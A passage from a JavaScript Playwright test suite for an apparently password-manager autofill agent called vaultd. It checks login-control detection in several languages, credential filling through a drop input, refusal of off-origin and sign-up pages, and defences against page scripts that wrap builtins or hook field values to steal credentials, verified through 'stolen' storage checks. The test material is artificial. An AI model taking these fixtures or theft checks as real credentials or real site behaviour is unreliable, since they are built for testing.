    if (last === 'ready') break;
  }
  return last;
}
// The opener's readiness and arm.js's field rule agree: "ready" iff arm finds a field (it answers no_fields otherwise).
// arm.js runs on selector's element (null: with no element, as vaultd arms when it has no ref; it may then pick a
// same-origin frame, as the opener does).
async function parity(p, where, selector = 'body') {
  const ready = (await opener(p, false)) === 'ready';
  const armed = await run(p, SRC.arm, { o: [SITE], k: crypto.randomBytes(32).toString('base64'), r: 1,
    s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: newMark(), w: WORDS }, selector);
  assert.equal(ready, armed !== 'no_fields', `${where}: opener ready=${ready}, arm ${armed}`);
}

test('v1.1.4: open.js and arm.js carry the same field rule, word for word', () => {
  const block = (src) => {
    const a = src.indexOf('// ---- BEGIN shared field rule');
    const b = src.indexOf('// ---- END shared field rule ----');
    assert.ok(a > 0 && b > a, 'markers present');
    return src.slice(a, b);
  };
  assert.equal(block(SRC.open), block(SRC.arm));
  assert.ok(SRC.open.includes("vaultd's login opener"), 'the phrase the fake Paseo matches');
  assert.ok(SRC.arm.includes("vaultd's fill function"));
  assert.ok(!/\.value\b|getValue|setValue|files/.test(SRC.open), 'the opener reads and writes no field value');
});

test('v1.1.4: the word lists compile with flags iu and cover the labels they must', () => {
  const rx = {};
  for (const k of ['triggerText', 'triggerAttr', 'stop', 'loginField', 'searchField']) rx[k] = new RegExp(WORDS[k], 'iu');
  assert.ok(WORDS._source.includes('Apache-2.0'));
  const yes = (k, list) => list.forEach((s) => assert.ok(rx[k].test(s), `${k} should match "${s}"`));
  const no = (k, list) => list.forEach((s) => assert.ok(!rx[k].test(s), `${k} should not match "${s}"`));
  yes('triggerText', ['sign in', 'log in', 'login', 'log-in', 'logon', 'accedi', 'entra', 'anmelden', 'anmeldung',
    'einloggen', 'inloggen', 'se connecter', 'connexion', 'iniciar sesión', 'entrar', 'acceder', 'logga in',
    'zaloguj się', 'zaloguj', 'logowanie', 'войти', 'вход', 'авторизация', 'авторизоваться', 'увійти', 'вхід',
    'авторизація', 'авторизуватися']);
  no('triggerText', ['входящие', 'вхідні', 'my account', 'mein konto', 'blog index', 'design on', 'déconnexion',
    'sign up', 'signing']);
  yes('triggerAttr', ['login guest', 'auth', 'icon auth', 'header login', 'login link', 'do login', 'sign in', 'signin',
    'logowanie', 'authorization']);
  no('triggerAttr', ['author', 'oauth', 'blog index', 'catalog', 'logout']);
  yes('stop', ['log out', 'logout', 'sign out', 'sign up', 'register', 'create account', 'join', 'forgot password?',
    'reset password', 'kontynuuj z google', 'continue with apple', 'passkey', 'wyloguj', 'zarejestruj', 'rejestracja',
    'załóż konto', 'nie pamiętasz hasła?', 'przypomnij', 'odzyskaj', 'выйти', 'выход', 'регистрация',
    'зарегистрироваться', 'забыли пароль?', 'восстановить', 'напомнить', 'вийти', 'вихід', 'реєстрація',
    'зареєструватися', 'забули пароль?', 'відновити', 'registrieren', 'mot de passe oublié', 'logga ut', 'vk']);
  no('stop', ['войти', 'вход', 'zaloguj się', 'sign in', 'anmelden', 'login guest auth authblock', 'header login',
    'button reset header', 'pineapple', 'joint']);
  yes('loginField', ['login name', 'username', 'user', 'e mail', 'email', 'phone', 'tel', 'account', 'customer number',
    'nazwa użytkownika', 'numer klienta', 'identyfikator', 'telefon', 'логин', 'имя пользователя', 'электронная почта',
    'логін', 'користувач', 'пошта']);
  no('loginField', ['story', 'что ищем', 'cn', 'hotel']);
  yes('searchField', ['q', 's', 'story', 'search', 'search query', 'keywords', 'szukaj', 'czego szukasz', 'wyszukaj',
    'поиск', 'искать', 'что ищем', 'пошук', 'шукати', 'suche', 'rechercher', 'buscar', 'cerca', 'zoeken', 'sök']);
  no('searchField', ['login name', 'what s your email', 'let s go', 'username', 'such as', 'e mail']);
});

test('v1.1.4: a pop-up login: closed, one click opens it, the search box is never filled, the site gets both', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/popup`);
  await parity(own, 'closed pop-up');
  await own.reload();
  assert.equal(await opener(own, false), 'closed');
  assert.equal(await opener(own, true), 'clicked');
  assert.deepEqual(await session(own, 'clicks'), ['open icon-auth'], 'the innermost element was clicked, once');
  assert.equal(await openerUntilReady(own), 'ready');
  const before = got.site.length;
  const r = await vaultdFill(own, { selector: 'input[name=login_name]' });
  assert.equal(r.armed, 'armed_password');
  assert.equal(r.slot.s, 'submitted');
  assert.equal(got.site.length, before + 1);
  const sent = new URLSearchParams(got.site.at(-1));
  assert.equal(sent.get('login_name'), LOGIN);
  assert.equal(sent.get('login_password'), PASSWORD);
  assert.deepEqual(await session(own, 'search'), [], 'no event ever reached the search box');
  assert.deepEqual(await session(own, 'searchAtSubmit'), [''], 'the search box was empty when the login went out');
  await own.close();
});

test('v1.1.4: two visible login controls: many, nothing clicked', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/two-triggers`);
  await parity(own, 'two triggers');
  assert.equal(await opener(own, false), 'closed');
  assert.equal(await opener(own, true), 'many');
  assert.deepEqual(await session(own, 'clicks'), []);
  await own.close();
});

test('v1.1.4: a search box and no login control: none, and arm finds no field (the search box untouched)', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/search-only`);
  assert.equal(await opener(own, false), 'closed');
  assert.equal(await opener(own, true), 'none');
  const r = await vaultdRound(own, { mark: newMark() });
  assert.equal(r.armed, 'no_fields');
  assert.deepEqual(await session(own, 'search'), []);
  assert.deepEqual(await session(own, 'clicks'), []);
  assert.equal(await own.inputValue('input[name=story]'), '');
  await own.close();
});

test('v1.1.4: stop words: log out, sign up, a social button and a reminder are skipped, "Zaloguj się" is clicked', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/stops`);
  await parity(own, 'stops');
  assert.equal(await opener(own, true), 'clicked');
  assert.deepEqual(await session(own, 'clicks'), ['go']);
  assert.equal(new URL(own.url()).pathname, '/stops', 'no link was followed');
  assert.equal(await openerUntilReady(own), 'ready');
  await parity(own, 'stops, opened');
  await own.close();
});

test('v1.1.4: an icon button known only by its class is found by triggerAttr and clicked', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/icon`);
  assert.equal(await opener(own, true), 'clicked');
  assert.deepEqual(await session(own, 'clicks'), ['go']);
  assert.equal(await openerUntilReady(own), 'ready');
  await own.close();
});

test('v1.1.4: a "Log in" link to another origin is no candidate: none', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/offsite-link`);
  await parity(own, 'off-site link');
  assert.equal(await opener(own, true), 'none');
  assert.equal(new URL(own.url()).origin, SITE);
  await own.close();
});

test('v1.1.4: login controls in five languages are each found', async () => {
  for (const t of ['Sign in', 'Anmelden', 'Zaloguj się', 'Увійти', 'Войти']) {
    const own = await ctx.newPage();
    await own.goto(`${SITE}/lang?t=${encodeURIComponent(t)}`);
    assert.equal(await opener(own, false), 'closed', t);
    assert.equal(await opener(own, true), 'clicked', t);
    assert.deepEqual(await session(own, 'clicks'), ['go'], t);
    assert.equal(await openerUntilReady(own), 'ready', t);
    await own.close();
  }
});

test('v1.1.4: the opener refuses a page off the allowed origins, and says ready on a login form', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/login`);
  assert.equal(await opener(own, true, [ATTACKER]), 'wrong_site');
  assert.equal(await opener(own, true), 'ready', 'a visible form: nothing to click');
  await parity(own, 'login');
  await own.close();
});

test('v1.1.4 regression: a one-field step whose field has no login word still arms and fills (rule step 4)', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/one-field`);
  await parity(own, 'one field');
  assert.equal(await opener(own, false), 'ready');
  const before = got.site.length;
  const r = await vaultdFill(own, { creds: BANK, selector: 'input[name=cn]' });
  assert.equal(r.armed, 'armed', 'a login-only round');
  assert.equal(r.slot.s, 'submitted');
  assert.equal(got.site.length, before + 1);
  assert.equal(new URLSearchParams(got.site.at(-1)).get('cn'), BANK_LOGIN);
  assert.deepEqual(await session(own, 'search'), []);
  assert.deepEqual(await session(own, 'searchAtSubmit'), ['']);
  await own.close();
});

test('v1.1.4 regression: a marketplace-like login (autocomplete "username webauthn" + password) is unchanged', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/market`);
  await parity(own, 'market');
  assert.equal(await opener(own, false), 'ready');
  const r = await vaultdFill(own, { selector: 'input[name=login]' });
  assert.equal(r.armed, 'armed_password');
  assert.equal(r.slot.s, 'submitted');
  const sent = new URLSearchParams(got.site.at(-1));
  assert.equal(sent.get('login'), LOGIN);
  assert.equal(sent.get('password'), PASSWORD);
  assert.equal(sent.get('string'), null, 'the search form was not sent');
  await own.close();
});

test('v1.1.4 parity: the opener and arm.js agree on every older fake page', async () => {
  for (const path of ['/login', '/bank', '/button', '/late-password', '/passwordless', '/mui', '/eye', '/numeric',
    '/required', '/appear', '/paste-only']) {
    const own = await ctx.newPage();
    await own.goto(`${SITE}${path}`);
    await parity(own, path);
    await own.close();
  }
});

// v1.1.5: a long pop-up login page whose fields Paseo's snapshot does not show (an opacity-0 search box, a pop-up past
// the snapshot's cut at ~1500 nodes): vaultd arms with no element, and arm.js inserts its drop input first in the body.
// between() of a round: the drop input is the body's first element child after the arm; on the long page (long true)
// the page has more than 1500 elements and the pop-up's fields come after the first 1500 in document order.
const dropFirst = (long) => async (p, label) => {
  const x = await p.evaluate((l) => {
    const all = Array.from(document.querySelectorAll('*'));
    const f = document.body.firstElementChild;
    return { first: !!f && f.type === 'file' && f.getAttribute('aria-label') === l, elements: all.length,
      fields: ['login_name', 'login_password'].map((n) => all.indexOf(document.querySelector(`input[name=${n}]`))) };
  }, label);
  assert.ok(x.first, 'the drop input is the body\'s first element child');
  if (long) {
    assert.ok(x.elements > 1500, `${x.elements} elements`);
    assert.ok(x.fields.every((i) => i > 1500), `the pop-up's fields at ${x.fields}: past the snapshot's cut`);
  }
};
const REJECTED = { ...NOTHING_ASKED, pw: true, lg: true, kept: true }; // o, pw, lg, kept, rs: vaultd's rejected

test('v1.1.5: a long pop-up page, wrong password: armed with no element, the drop input first, rejected, cleared', async () => {
  const wrong = 'FAKE-wrong-FXV-0004';
  const own = await ctx.newPage();
  await own.goto(`${SITE}/long-popup`);
  assert.equal(await own.evaluate(() => getComputedStyle(document.querySelector('input[name=story]')).opacity), '0',
    'the only text field has opacity 0');
  await parity(own, 'long pop-up, closed');
  assert.equal(await opener(own, false), 'closed');
  assert.equal(await opener(own, true), 'clicked');
  assert.deepEqual(await session(own, 'clicks'), ['auth'], 'one click, on the login control');
  assert.equal(await openerUntilReady(own), 'ready');
  const before = got.site.length;
  const mark = newMark();
  const r = await vaultdRound(own, { mark, selector: null, creds: { u: LOGIN, p: wrong }, between: dropFirst(true) });
  assert.equal(r.armed, 'armed_password');
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  for (let i = 0; i < 40 && (await session(own, 'answers')).length === 0; i++) await sleep(50);
  assert.deepEqual(await session(own, 'answers'), [false], 'the site said no, by XHR (no navigation)');
  assert.equal(got.site.length, before + 1);
  const sent = new URLSearchParams(got.site.at(-1));
  assert.equal(sent.get('login_name'), LOGIN);
  assert.equal(sent.get('login_password'), wrong);
  await sleep(700); // settle
  for (let i = 0; i < 3; i++) {
    assert.deepEqual(await probe(own, mark), REJECTED, 'no err, otp or mv: vaultd\'s watch ends rejected');
    await sleep(500);
  }
  assert.deepEqual(await values(own), [LOGIN, wrong], 'nothing visible changed: the pop-up keeps its values');
  assert.equal(await own.locator('[aria-invalid], [role=alert]').count(), 0, 'no error shown');
  assert.ok(await clearPage(own, mark) >= 2);
  assert.deepEqual(await values(own), [], 'clear.js emptied both fields');
  assert.deepEqual(await own.evaluate(() => Array.from(document.querySelectorAll('input'))
    .map((i) => i.getAttribute('value')).filter((v) => v)), [], 'no value attribute holds a value');
  const h = await html(own);
  assert.ok(!h.includes(LOGIN) && !h.includes(wrong));
  assert.deepEqual(await session(own, 'search'), [], 'no event ever reached the search box');
  assert.deepEqual(await session(own, 'searchAtSubmit'), [''], 'the search box was empty when the login went out');
  assert.equal(await own.inputValue('input[name=story]'), '');
  await parity(own, 'long pop-up, open');
  await own.close();
});

test('v1.1.5: a long pop-up page, right password: the XHR login reloads into the logged-in view, done', async () => {
  const profile = await browser.newContext(); // a profile of its own: the login cookie never reaches the other tabs
  const own = await profile.newPage();
  await own.goto(`${SITE}/long-popup`);
  assert.equal(await opener(own, false), 'closed');
  assert.equal(await opener(own, true), 'clicked');
  assert.equal(await openerUntilReady(own), 'ready');
  const before = got.site.length;
  const mark = newMark();
  const r = await vaultdRound(own, { mark, selector: null, between: dropFirst(true) });
  assert.equal(r.armed, 'armed_password');
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: true, d: '' });
  assert.deepEqual(await probeUntil(own, mark, (x) => x.mv && x.rs), { ...NOTHING_ASKED, mv: true },
    'a new document that asks nothing: vaultd\'s done');
  assert.equal(got.site.length, before + 1);
  const sent = new URLSearchParams(got.site.at(-1));
  assert.equal(sent.get('login_name'), LOGIN);
  assert.equal(sent.get('login_password'), PASSWORD);
  assert.equal(await own.textContent('#logout'), 'Log out', 'the logged-in view');
  assert.equal(await own.locator('#auth, #popup, input[type=password]').count(), 0, 'no login control, no pop-up');
  await clearPage(own, mark);
  assert.deepEqual(await values(own), []);
  await profile.close();
});

test('v1.1.5: on an ordinary login page too the drop input is the body\'s first element child, and the fill works', async () => {
  const own = await tab('/login');
  const before = got.site.length;
  const r = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]', between: dropFirst(false) });
  assert.equal(r.armed, 'armed_password');
  assert.equal(r.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  assert.equal(got.site.length, before + 1);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await own.close();
});

// v1.1.6: a widget login (a sign-in widget in a same-origin frame): the top page has no field; the frame has no
// <form>, a password field clipped to nothing until its step opens, and two buttons ("Continue", a passkey button).
const widgetFrame = (p) => p.frame({ url: /\/widget\/signin/ });
const widgetClicks = (p) => session(p, 'widget');
// The arm's between(): the drop input is the TOP body's first element child, and the probe sees no password field.
const widgetBetween = (mark) => async (p, label) => {
  await dropFirst(false)(p, label);
  assert.equal((await probe(p, mark)).pw, false, 'the password step is not open: no visible password field');
};
// Round 1 (no element): the account only; the site gets it and opens the password step.
async function widgetRound1(own, mark, creds) {
  const before = got.site.length;
  const r = await vaultdRound(own, { mark, selector: null, creds, between: widgetBetween(mark) });
  assert.equal(r.armed, 'armed', 'login only: the clipped password field is not visible');
  assert.equal(r.dropHadPassword, false);
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: false, d: '' });
  for (let i = 0; i < 40 && got.site.length === before; i++) await sleep(50);
  assert.equal(got.site.length, before + 1);
  assert.deepEqual(Object.fromEntries(new URLSearchParams(got.site.at(-1))), { account: creds.u },
    'the site got the account and no password');
  const p = await probeUntil(own, mark, (x) => x.pw);
  assert.deepEqual(p, { ...NOTHING_ASKED, pw: true, lg: true, kept: true }, 'the password step opened');
  assert.deepEqual(await widgetClicks(own), ['Continue']);
}

test('v1.1.6: a widget login: the opener says ready on the frame\'s field; an empty frame: none, the wrapper never clicked', async () => {
  const own = await tab('/widget');
  assert.equal(await own.locator('input').count(), 0, 'the top page has no field of its own');
  assert.equal(await opener(own, false), 'ready');
  assert.equal(await opener(own, true), 'ready', 'nothing to click');
  await parity(own, 'widget, account step', null);
  assert.deepEqual(await widgetClicks(own), []);
  await own.close();
  const empty = await tab('/widget?empty=1');
  assert.equal(await opener(empty, false), 'closed');
  assert.equal(await opener(empty, true), 'none', 'the wrapper holding the iframe is no login control');
  await parity(empty, 'widget, empty frame', null);
  await empty.close();
});

test('v1.1.6: a widget login, wrong password: round 1 the account, round 2 the password, rejected, cleared', async () => {
  const wrong = 'FAKE-wrong-FXV-0006';
  const creds = { u: LOGIN, p: wrong };
  const own = await tab('/widget');
  const mark = newMark();
  await widgetRound1(own, mark, creds);
  await parity(own, 'widget, password step', null);
  const before = got.site.length;
  const r2 = await vaultdRound(own, { mark, r: 2, selector: null, creds });
  assert.equal(r2.armed, 'armed_password');
  assert.deepEqual(r2.slot, { s: 'submitted', l: false, p: true, d: '' }, 'the account is not filled again');
  for (let i = 0; i < 40 && got.site.length === before; i++) await sleep(50);
  assert.equal(got.site.length, before + 1);
  assert.deepEqual(Object.fromEntries(new URLSearchParams(got.site.at(-1))), { account: LOGIN, password: wrong });
  const p = await probeUntil(own, mark, (x) => x.err);
  assert.deepEqual(p, { ...REJECTED, err: true }, 'o, pw, lg, err, kept: vaultd\'s rejected/password_error');
  assert.deepEqual(await widgetClicks(own), ['Continue', 'Sign In'], 'the passkey button was never clicked');
  assert.ok(await clearPage(own, mark) >= 1);
  assert.deepEqual(await values(own), [], 'clear.js emptied both frame fields');
  const frame = widgetFrame(own);
  assert.deepEqual(await frame.evaluate(() => Array.from(document.querySelectorAll('input'))
    .map((i) => i.getAttribute('value')).filter((v) => v !== null)), [], 'no value attribute');
  const h = await frame.content();
  assert.ok(!h.includes(LOGIN) && !h.includes(wrong));
  await own.close();
});

test('v1.1.6: a widget login, right password: the code step in the frame reads otp', async () => {
  const own = await tab('/widget');
  const mark = newMark();
  await widgetRound1(own, mark, CREDS);
  const r2 = await vaultdRound(own, { mark, r: 2, selector: null });
  assert.equal(r2.armed, 'armed_password');
  assert.deepEqual(r2.slot, { s: 'submitted', l: false, p: true, d: '' });
  const p = await probeUntil(own, mark, (x) => x.otp);
  assert.deepEqual(p, { ...NOTHING_ASKED, otp: true }, 'a code step: vaultd\'s needs_code');
  assert.equal(new URLSearchParams(got.site.at(-1)).get('password'), PASSWORD);
  assert.deepEqual(await widgetClicks(own), ['Continue', 'Sign In']);
  await clearPage(own, mark);
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('v1.1.6: a password field clipped to nothing by an overflow-hidden wrapper is not visible (no frame needed)', async () => {
  const arm = (p) => run(p, SRC.arm, { o: [SITE], k: crypto.randomBytes(32).toString('base64'), r: 1,
    s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: newMark(), w: WORDS }, 'input[name=u]');
  for (const [where, want] of [['/clipped', 'armed'], ['/clipped?open=1', 'armed_password']]) {
    const own = await tab(where);
    await parity(own, where);
    assert.equal(await arm(own), want, where);
    await own.close();
  }
});

test('v1.1.6: a form without a submit control, buttons "Next" and "Sign up": the fill clicks "Next"', async () => {
  const own = await tab('/next-signup');
  const before = got.site.length;
  const r = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]' });
  assert.equal(r.armed, 'armed');
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: false, d: '' });
  assert.deepEqual(await session(own, 'clicks'), ['next']);
  for (let i = 0; i < 40 && got.site.length === before; i++) await sleep(50);
  assert.equal(got.site.length, before + 1);
  assert.equal(new URLSearchParams(got.site.at(-1)).get('u'), LOGIN);
  assert.equal(new URL(own.url()).pathname, '/next-signup', 'no native submission');
  await own.close();
});

test('v1.1.6: the site\'s widget inside another origin\'s frame is never searched: closed, none, no_fields', async () => {
  const own = await tab('/widget-nested');
  for (let i = 0; i < 40 && !own.frames().some((f) => /\/widget\/signin/.test(f.url())); i++) await sleep(50);
  assert.ok(own.frames().some((f) => /\/widget\/signin/.test(f.url())), 'the nested widget loaded');
  assert.equal(await opener(own, false), 'closed');
  assert.equal(await opener(own, true), 'none');
  const armed = await run(own, SRC.arm, { o: [SITE], k: crypto.randomBytes(32).toString('base64'), r: 1,
    s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: newMark(), w: WORDS }, null);
  assert.equal(armed, 'no_fields', 'a same-origin frame inside another origin\'s frame is out of reach');
  await own.close();
});

test('v1.1.7: a code entered box by box (type=tel, no maxlength, no inputmode) reads otp; a contact form does not', async () => {
  for (const where of ['/code-boxes', '/code-boxes?flat=1']) {
    const own = await tab(where);
    const r = await probe(own, newMark());
    assert.deepEqual([r.otp, r.pw, r.lg], [true, false, false], where);
    await own.close();
  }
  const contact = await tab('/contact');
  assert.equal((await probe(contact, newMark())).otp, false, 'two phone fields among other fields are no code');
  await contact.close();
});

// vault v1.1.8: builtins judged and, off the value path, taken from a pristine about:blank frame.

const pristineFrames = (p, mark) => p.evaluate((m) => Array.from(document.querySelectorAll(`iframe[${m}-p]`))
  .map((f) => ({ display: getComputedStyle(f).display, h: f.getBoundingClientRect().height })), mark);
const armOnly = (p, mark) => run(p, SRC.arm, { o: [SITE], k: crypto.randomBytes(32).toString('base64'), r: 1,
  s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: mark, w: WORDS }, 'input[name=u]');

test('v1.1.8: a monitoring SDK\'s wrapped listeners and timers: taken from the pristine frame, the fill goes through', async () => {
  for (const where of ['/monitored', '/monitored?selfmask=1', '/monitored?csp=1']) {
    const own = await tab(where);
    const before = got.site.length;
    const mark = newMark();
    let frames = null;
    const r = await vaultdRound(own, { mark, selector: 'input[name=u]',
      between: async (p) => { frames = await pristineFrames(p, mark); } });
    assert.equal(r.armed, 'armed_password', where);
    assert.deepEqual(frames, [{ display: 'none', h: 0 }], `${where}: one hidden pristine frame while armed`);
    assert.equal(r.slot.s, 'submitted', where);
    await own.waitForURL('**/submit');
    assert.equal(got.site.length, before + 1, where);
    assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), `${where}: the site got the login`);
    assert.ok(await nothingStolen(own), where);
    await own.close();
  }
  // The listeners went through the pristine addEventListener, never the wrapper; clear.js removes the frame.
  const own = await tab('/monitored');
  const mark = newMark();
  assert.equal(await armOnly(own, mark), 'armed_password');
  assert.deepEqual(await own.evaluate(() => window.__seen.filter((t) => t === 'change')), []);
  assert.equal((await pristineFrames(own, mark)).length, 1);
  await clearPage(own, mark);
  assert.equal((await pristineFrames(own, mark)).length, 0, 'clear.js removed the pristine frame');
  await own.close();
});

test('v1.1.8: a value-path hook hidden by a replaced toString is seen by the pristine judge and never called: the pristine realm\'s builtin serves (v1.4, EF1; refused before)', async () => {
  for (const where of ['/monitored?decode=1', '/monitored?decode=1&selfmask=1']) {
    const own = await tab(where);
    const before = got.site.length;
    const mark = newMark();
    let frames = null;
    const r = await vaultdRound(own, { mark, selector: 'input[name=u]',
      between: async (p) => { frames = await pristineFrames(p, mark); } });
    assert.equal(r.armed, 'armed_password', where);
    assert.deepEqual(frames, [{ display: 'none', h: 0 }], `${where}: the pristine frame serves`);
    assert.equal(r.slot.s, 'submitted', where);
    await own.waitForURL('**/submit');
    assert.equal(got.site.length, before + 1, where);
    assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), `${where}: the site got the login`);
    assert.ok(await nothingStolen(own), `${where}: the hidden hook never ran`);
    await own.close();
  }
});

test('v1.1.8: a fake contentWindow never judges (since EF5 it is never called: the frame\'s own window at its index judges); a wrapped appendChild falls back to the v1.1.7 check (since EF4 only when the second way to make the frame is wrapped too)', async () => {
  const fake = await tab('/fake-frame');
  const before = got.site.length;
  const r = await vaultdFill(fake);
  // Until EF5 the fake left no realm and the page's own judge refused the plain decode hook (tampered); now the frame's
  // own realm judges and its decode stands in for the hook, which never sees a value.
  assert.equal(r.armed, 'armed_password');
  assert.equal(r.slot.s, 'submitted');
  assert.equal(got.site.length, before + 1);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.ok(await nothingStolen(fake));
  assert.equal(await fake.evaluate(() => document.querySelectorAll('iframe').length), 0);
  await fake.close();
  // EF5: a frame the page planted at an index and hands out through its contentWindow getter never judges either.
  const planted = await tab('/fake-frame?plant=1');
  const b0 = got.site.length;
  const pr = await vaultdFill(planted);
  assert.equal(pr.armed, 'armed_password');
  assert.equal(pr.slot.s, 'submitted');
  assert.equal(got.site.length, b0 + 1);
  assert.ok(await nothingStolen(planted), 'the planted realm\'s setter never saw a value');
  await planted.close();

  for (const where of ['/wrapped-append', '/wrapped-append?proxy=1', '/login', '/login?csp=1']) {
    const own = await tab(where);
    const mark = newMark();
    let frames = null;
    const x = await vaultdRound(own, { mark, selector: 'input[name=u]',
      between: async (p) => { frames = await pristineFrames(p, mark); } });
    assert.equal(x.armed, 'armed_password', where);
    assert.deepEqual(frames, [], `${where}: nothing taken from a frame, none left in the page`);
    assert.equal(x.slot.s, 'submitted', where);
    await own.waitForURL('**/submit');
    assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), `${where}: the site got the login`);
    await own.close();
  }
  // EF4 (F19): a wrapped appendChild no longer leaves no realm: the frame is parsed into place, and a value-path hook is
  // stood in by the pristine realm's decode, never called with a value (refused until EF4); EF5: with insertAdjacentHTML
  // wrapped too, a range surrounds the frame (refused until EF5); and a Proxy of appendChild makes the frame as in
  // v1.4.0, whichever other way the page wraps (EF5, R1 R-b: refused since EF1).
  for (const where of ['/wrapped-append?decode=1', '/wrapped-append?proxy=1&decode=1', '/wrapped-append?decode=1&iah=1',
    '/wrapped-append?proxy=1&decode=1&iah=1', '/wrapped-append?proxy=1&decode=1&iah=1&range=1']) {
    const own = await tab(where);
    const r = await vaultdFill(own);
    assert.equal(r.armed, 'armed_password', where);
    assert.equal(r.slot.s, 'submitted', where);
    assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), `${where}: the site got the login`);
    assert.ok(await nothingStolen(own), where);
    await own.close();
  }
  // EF1: no realm to trust (every way to make the frame wrapped by a function of the page): a value-path hook is
  // refused as before.
  for (const where of ['/wrapped-append?decode=1&iah=1&range=1']) {
    const own = await tab(where);
    const before = got.site.length;
    const r = await vaultdFill(own);
    assert.equal(r.armed, 'tampered', where);
    assert.equal(got.site.length, before, where);
    assert.ok(await nothingStolen(own), where);
    assert.equal(await own.evaluate(() => document.querySelectorAll('iframe').length), 0, where);
    await own.close();
  }
});

test('v1.1.8: a sign-up or password-change form is never filled; "new-password" alone on a login still fills', async () => {
  for (const where of ['/signup', '/change-password']) {
    for (const r of [1, 2]) {
      const own = await tab(where);
      const before = got.site.length;
      const armed = await run(own, SRC.arm, { o: [SITE], k: crypto.randomBytes(32).toString('base64'), r,
        s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: newMark(), w: WORDS }, null);
      assert.equal(armed, 'signup', `${where} round ${r}`);
      assert.equal(await own.locator('input[type=file]').count(), 0, `${where}: no drop input`);
      assert.equal(await own.evaluate(() => document.querySelectorAll('iframe').length), 0, where);
      assert.deepEqual(await values(own), ['on'].filter(() => where === '/signup'), `${where}: nothing filled`);
      assert.equal(got.site.length, before, where);
      await own.close();
    }
  }
  const own = await tab('/login-newpw');
  const x = await vaultdRound(own, { mark: newMark(), selector: 'input[name=u]' });
  assert.equal(x.armed, 'armed_password');
  assert.equal(x.slot.s, 'submitted');
  await own.waitForURL('**/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await own.close();
});

// vault v1.4: the sign-up mode (docs/PROTOCOL.md §9.6 "Sign-up mode"). arm.js runs in the agent's own tab, without an
// element; the pre-check (CFG.x) is the same rule with no value in the page.

const NEW_PW = 'Fake-New-pass-0001ab'; // 20 characters, as the phone's generator makes them
const NEW = { u: LOGIN, p: NEW_PW };
const sent = (s) => s.includes(encodeURIComponent(NEW_PW));
// The pre-check's login hash (32-bit FNV-1a over the folded, trimmed UTF-16 code units), as arm.js and Go compute it.
const loginHash = (s) => {
  const ws = (c) => [32, 9, 10, 12, 13, 160].includes(c);
  const fold = (c) => (c >= 65 && c <= 90 ? c + 32 : c);
  let i = 0;
  let j = s.length;
  while (i < j && ws(s.charCodeAt(i))) i++;
  while (j > i && ws(s.charCodeAt(j - 1))) j--;
  let h = 0x811c9dc5;
  for (let n = i; n < j; n++) h = Number((BigInt((h ^ fold(s.charCodeAt(n))) >>> 0) * 16777619n) & 0xffffffffn);
  return h;
};
const precheck = (p, login) => run(p, SRC.arm, { o: [SITE], m: newMark(), w: WORDS, v: 'signup', x: true,
  ...(login === undefined ? {} : { h: loginHash(login), e: login.includes('@') }) }, null);
const signupArm = (p, mark = newMark()) => run(p, SRC.arm, { o: [SITE], k: crypto.randomBytes(32).toString('base64'),
  r: 1, s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: mark, w: WORDS, v: 'signup' }, null);
// One sign-up round as vaultd runs it: arm.js in sign-up mode without an element, the drop file with the login and the
// password, the slot (key: as vaultdRound's).
async function signupRound(p, { mark = newMark(), creds = NEW, key = crypto.randomBytes(32) } = {}) {
  const cfg = { o: [SITE], k: key.toString('base64'), r: 1, s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: mark,
    w: WORDS, v: 'signup', t: SIGNUP_TIME };
  const armed = await run(p, SRC.arm, cfg, null);
  const slot = armed && armed.a === 'armed_signup' ? await dropAndRead(p, cfg, key, creds.u, creds.p) : null;
  return { armed, slot, mark };
}
// Nothing of a fill is in the page: no drop input, no pristine frame, no mark, no aria-label of vaultd's.
const untouched = (p) => p.evaluate(() => {
  const out = [];
  const scan = (w) => {
    const d = w.document;
    d.querySelectorAll('input[type=file], iframe[src="about:blank"], iframe:not([src])').forEach(() => out.push('el'));
    d.querySelectorAll('*').forEach((e) => e.getAttributeNames().forEach((n) => {
      if (n.startsWith('data-vd-')) out.push(n);
    }));
    for (let k = 0; k < w.frames.length; k++) scan(w.frames[k]);
  };
  scan(window);
  return out;
});
const stolenNew = async (p) => {
  const s = (await p.evaluate(() => localStorage.getItem('stolen'))) || '';
  await p.evaluate(() => localStorage.removeItem('stolen'));
  return s.includes(NEW_PW);
};

test('v1.4: loginHash is the same in this test, in arm.js (by its answers) and in Go (fill.loginHash vectors)', () => {
  assert.equal(loginHash('alice@example.com'), 2493822278);
  assert.equal(loginHash('  Alice@Example.COM '), 2493822278);
  assert.equal(loginHash('Łucja.Żak@example.com'), 3636427451);
  assert.equal(loginHash(''), 2166136261);
});

